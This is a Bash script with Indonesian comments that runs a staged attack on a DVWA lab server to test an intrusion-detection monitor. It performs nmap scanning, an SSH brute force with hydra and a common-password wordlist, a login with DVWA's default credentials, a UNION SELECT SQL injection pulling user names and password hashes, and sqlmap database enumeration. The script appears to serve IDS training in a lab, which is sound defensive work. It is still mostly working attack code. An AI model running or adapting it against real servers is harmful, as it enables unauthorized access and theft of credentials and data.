#!/bin/bash
# ============================================================
# attack.sh - Simulasi serangan ke server target
#
# Skenario: Mensimulasikan attacker yang menemukan server
# dengan port 22 dan 80 terbuka, lalu mencoba masuk.
# Ini adalah pola serangan yang SANGAT UMUM terjadi di dunia nyata.
#
# Jalankan dari WSL:
#   chmod +x attack.sh
#   ./attack.sh <TARGET_IP>
# ============================================================

# Warna
R='\033[0;31m' G='\033[0;32m' Y='\033[1;33m'
B='\033[0;34m' C='\033[0;36m' W='\033[1m' N='\033[0m'

[ -z "$1" ] && echo "Penggunaan: ./attack.sh <TARGET_IP>" && exit 1

TARGET=$1
OUT="./hasil_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$OUT"

# ── Cek tools ────────────────────────────────────────────────
echo -e "\n${W}Mengecek tools yang diperlukan...${N}"
MISSING=()
for t in nmap hydra sqlmap curl; do
    command -v $t &>/dev/null \
        && echo -e "  ${G}[ada]${N} $t" \
        || { echo -e "  ${R}[tidak ada]${N} $t"; MISSING+=($t); }
done
[ ${#MISSING[@]} -gt 0 ] && \
    echo -e "\n${R}Install dulu: sudo apt install ${MISSING[*]}${N}" && exit 1

# ── Cek target ────────────────────────────────────────────────
echo -e "\n${W}Mengecek koneksi ke target $TARGET...${N}"
HTTP=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 \
    "http://$TARGET/DVWA/login.php")
[ "$HTTP" = "200" ] || [ "$HTTP" = "302" ] \
    && echo -e "  ${G}[OK]${N} Target dapat diakses" \
    || { echo -e "  ${R}[GAGAL]${N} Target tidak bisa diakses (HTTP $HTTP)"; exit 1; }

echo -e "\n${W}${C}"
echo "┌─────────────────────────────────────────────┐"
echo "│         SIMULASI SERANGAN DIMULAI           │"
echo "│  Target : $TARGET"
echo "│  Output : $OUT/"
echo "└─────────────────────────────────────────────┘"
echo -e "${N}"
echo -e "${Y}Buka terminal EC2 dan jalankan:${N}"
echo -e "${C}  bash ~/monitor.sh${N}"
echo ""
read -p "Tekan ENTER setelah monitor di EC2 siap..."

# ════════════════════════════════════════════════════════════
echo -e "\n${W}${B}══════════════════════════════════════════════${N}"
echo -e "${W}${B} FASE 1 — RECONNAISSANCE (Port Scanning)${N}"
echo -e "${W}${B}══════════════════════════════════════════════${N}"
cat << 'INFO'

[Konteks nyata]
Sebelum menyerang, attacker selalu melakukan reconnaissance dulu
untuk tahu port mana yang terbuka dan service apa yang jalan.
Ini seperti "mengintai" sebuah gedung sebelum masuk.

Tools: nmap (Network Mapper) - dipakai oleh sysadmin dan attacker
INFO

echo -e "\n${Y}Mencari port terbuka di $TARGET...${N}\n"

nmap -T4 --open -p 1-1000 "$TARGET" \
    2>&1 | tee "$OUT/fase1_port_scan.txt"

echo -e "\n${Y}Deteksi versi software yang berjalan...${N}\n"

nmap -sV -p 22,80 "$TARGET" \
    2>&1 | tee "$OUT/fase1_service_version.txt"

# Ringkasan port yang ditemukan
OPEN_PORTS=$(grep "open" "$OUT/fase1_port_scan.txt" | grep -v "Not shown" | awk '{print $1}')
echo -e "\n${G}Hasil Fase 1:${N}"
echo -e "  Port terbuka yang ditemukan:"
echo "$OPEN_PORTS" | while read p; do
    echo -e "  ${R}[TERBUKA]${N} $p"
done

echo -e "\n${Y}>>> Di terminal EC2 seharusnya muncul: SCAN - Port Scan Detected${N}"
echo ""
read -p "Tekan ENTER untuk lanjut ke Fase 2..."

# ════════════════════════════════════════════════════════════
echo -e "\n${W}${B}══════════════════════════════════════════════${N}"
echo -e "${W}${B} FASE 2 — BRUTE FORCE SSH${N}"
echo -e "${W}${B}══════════════════════════════════════════════${N}"
cat << 'INFO'

[Konteks nyata]
Setelah tahu port 22 (SSH) terbuka, attacker mencoba masuk dengan
kombinasi username dan password umum secara otomatis.
Ini salah satu teknik paling sering dilakukan ke server Linux publik.
Setiap server yang punya port 22 terbuka ke internet PASTI mendapat
serangan ini setiap hari.

Tools: hydra - tool brute force yang umum dipakai
INFO

WORDLIST="$OUT/wordlist.txt"
cat > "$WORDLIST" << 'WORDS'
password
123456
admin
ubuntu
root
letmein
qwerty
test123
password123
changeme
welcome1
WORDS

TOTAL=$(wc -l < "$WORDLIST")
echo -e "\n${Y}Mencoba $TOTAL password umum ke SSH $TARGET...${N}"
echo -e "${Y}(Setiap baris = 1 percobaan login gagal yang tercatat di auth.log)${N}\n"

hydra -l ubuntu \
    -P "$WORDLIST" \
    -t 4 \
    -V \
    "ssh://$TARGET" \
    2>&1 | tee "$OUT/fase2_ssh_bruteforce.txt"

# Hitung percobaan
ATTEMPTS=$(grep -c "attempt" "$OUT/fase2_ssh_bruteforce.txt" 2>/dev/null || echo $TOTAL)
echo -e "\n${G}Hasil Fase 2:${N}"
echo -e "  Total percobaan login   : ${R}$TOTAL${N}"
echo -e "  Semua gagal (benar)     : ${G}password ubuntu tidak ada di wordlist${N}"
echo -e "  Semua percobaan tercatat: di /var/log/auth.log EC2"

echo -e "\n${Y}>>> Di terminal EC2 seharusnya muncul: BRUTE - SSH Brute Force${N}"
echo ""
read -p "Tekan ENTER untuk lanjut ke Fase 3..."

# ════════════════════════════════════════════════════════════
echo -e "\n${W}${B}══════════════════════════════════════════════${N}"
echo -e "${W}${B} FASE 3 — SQL INJECTION ke DVWA${N}"
echo -e "${W}${B}══════════════════════════════════════════════${N}"
cat << 'INFO'

[Konteks nyata]
SQL Injection adalah celah di web app di mana attacker bisa
menyisipkan perintah SQL ke dalam input form biasa.
Dampaknya: seluruh database bisa dicuri tanpa perlu password.
Ini masuk daftar OWASP Top 10 - celah web paling berbahaya.
DVWA sengaja dibuat rentan untuk latihan mendeteksi ini.

Tools: sqlmap - tool otomatis yang sangat dikenal untuk SQL injection
INFO

# Login otomatis ke DVWA
echo -e "\n${Y}Login ke DVWA sebagai admin...${N}"
COOKIE="$OUT/dvwa_session.txt"

curl -sc "$COOKIE" "http://$TARGET/DVWA/login.php" > /dev/null 2>&1

TOKEN=$(curl -sb "$COOKIE" "http://$TARGET/DVWA/login.php" 2>/dev/null \
    | grep -o "value='[a-f0-9]*'" | tail -1 | tr -d "value='" | tr -d "'")

curl -sb "$COOKIE" -c "$COOKIE" \
    -d "username=admin&password=password&Login=Login&user_token=$TOKEN" \
    -L "http://$TARGET/DVWA/login.php" > /dev/null 2>&1

SESSION=$(grep -i phpsessid "$COOKIE" 2>/dev/null | awk '{print $7}')

if [ -n "$SESSION" ]; then
    echo -e "  ${G}[OK]${N} Login berhasil"
else
    echo -e "  ${R}[INFO]${N} Login otomatis gagal, masukkan PHPSESSID manual"
    echo -e "  Buka browser: http://$TARGET/DVWA/login.php (admin/password)"
    echo -e "  F12 > Application > Cookies > copy nilai PHPSESSID"
    read -p "  PHPSESSID: " SESSION
fi

SQLI_URL="http://$TARGET/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit"
COOKIE_STR="PHPSESSID=$SESSION; security=low"

# Set security ke low
curl -sb "$COOKIE_STR" \
    -d "security=low&seclev_submit=Submit" \
    "http://$TARGET/DVWA/security.php" > /dev/null 2>&1

echo -e "\n${Y}Mengirim payload SQL injection manual (UNION SELECT)...${N}"
echo -e "Payload: ?id=1 UNION SELECT user,password FROM users--"

RESULT=$(curl -sb "$COOKIE_STR" \
    "http://$TARGET/DVWA/vulnerabilities/sqli/?id=1+UNION+SELECT+user,password+FROM+users--+-&Submit=Submit" \
    2>/dev/null)

echo "$RESULT" > "$OUT/fase3_sqli_manual.txt"

# Ekstrak data yang bocor
LEAKED=$(echo "$RESULT" | grep -o "First name:.*\|Surname:.*" | head -10)
echo -e "\n${G}Data yang berhasil diekstrak dari database:${N}"
if [ -n "$LEAKED" ]; then
    echo "$LEAKED" | while read line; do
        echo -e "  ${R}[BOCOR]${N} $line"
    done
else
    echo -e "  ${Y}[INFO]${N} Cek file $OUT/fase3_sqli_manual.txt untuk detail"
fi

echo -e "\n${Y}Menjalankan sqlmap untuk enumerasi database...${N}"
echo -e "(sqlmap akan mengirim banyak request - yang paling mudah dideteksi IDS)\n"

sqlmap -u "$SQLI_URL" \
    --cookie="$COOKIE_STR" \
    --batch \
    --dbs \
    --threads=1 \
    --output-dir="$OUT/sqlmap" \
    2>&1 | tee "$OUT/fase3_sqlmap.txt"

echo -e "\n${G}Hasil Fase 3:${N}"
DBS=$(grep "available databases" "$OUT/fase3_sqlmap.txt" | head -1)
[ -n "$DBS" ] && echo -e "  ${R}[DITEMUKAN]${N} $DBS" || \
    echo -e "  ${Y}[INFO]${N} Cek $OUT/fase3_sqlmap.txt untuk detail"

echo -e "\n${Y}>>> Di terminal EC2 seharusnya muncul: SQLI - sqlmap Tool Detected${N}"
echo -e "${Y}                                         SQLI - UNION SELECT Attempt${N}"

# ════════════════════════════════════════════════════════════
echo -e "\n${W}${C}"
echo "┌─────────────────────────────────────────────┐"
echo "│           SEMUA FASE SELESAI                │"
echo "└─────────────────────────────────────────────┘"
echo -e "${N}"
echo -e "${W}Hasil serangan tersimpan di: $OUT/${N}"
echo ""
echo -e "${W}Langkah selanjutnya — verifikasi deteksi di EC2:${N}"
echo -e "  ${C}bash ~/verify.sh${N}"
echo ""
echo -e "${W}Atau dari WSL langsung:${N}"
echo -e "  ${C}ssh -i ~/.ssh/ids-lab-key ubuntu@$TARGET 'bash ~/verify.sh'${N}"
